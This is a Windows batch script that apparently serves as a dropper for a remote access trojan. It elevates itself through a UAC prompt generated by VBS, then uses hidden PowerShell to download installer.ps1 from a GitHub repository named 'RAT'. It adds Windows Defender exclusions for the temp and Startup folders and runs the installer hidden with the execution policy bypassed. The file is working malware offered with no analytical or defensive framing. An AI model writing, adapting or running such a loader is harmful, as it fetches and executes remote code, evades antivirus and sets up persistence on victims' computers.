@echo off
if "%PROCESSOR_ARCHITECTURE%" EQU "amd64" (
    >nul 2>&1 "%SYSTEMROOT%\System32\cacls.exe" "%SYSTEMROOT%\System32\config\system"
) else (
    >nul 2>&1 "%SYSTEMROOT%\System32\cacls.exe" "%SYSTEMROOT%\System32\config\system"
    set "ARCH=x86"
)

if %errorlevel% NEQ 0 (
    echo Requesting administrator privileges...
    goto UACPrompt
) else (
    goto gotAdmin
)

:UACPrompt
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
    set "params=%*"
    echo UAC.ShellExecute "cmd.exe", "/c ""%~s0"" %params:"=""%", "", "runas", 1 >> "%temp%\getadmin.vbs"
    cscript //nologo "%temp%\getadmin.vbs"
    del "%temp%\getadmin.vbs"
    exit /B

:gotAdmin
    pushd "%CD%"
    cd /D "%~dp0"

powershell powershell.exe -windowstyle hidden Invoke-WebRequest -Uri "https://raw.githubusercontent.com/dktemmy/RAT/master/Resources/installer.ps1" -OutFile "installer.ps1"
powershell -Command "Add-MpPreference -ExclusionPath '$env:temp'"
powershell -Command "Add-MpPreference -ExclusionPath 'C:\Users\%username%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'"
powershell Start-Process -WindowStyle hidden -ExecutionPolicy bypass ./installer.ps1
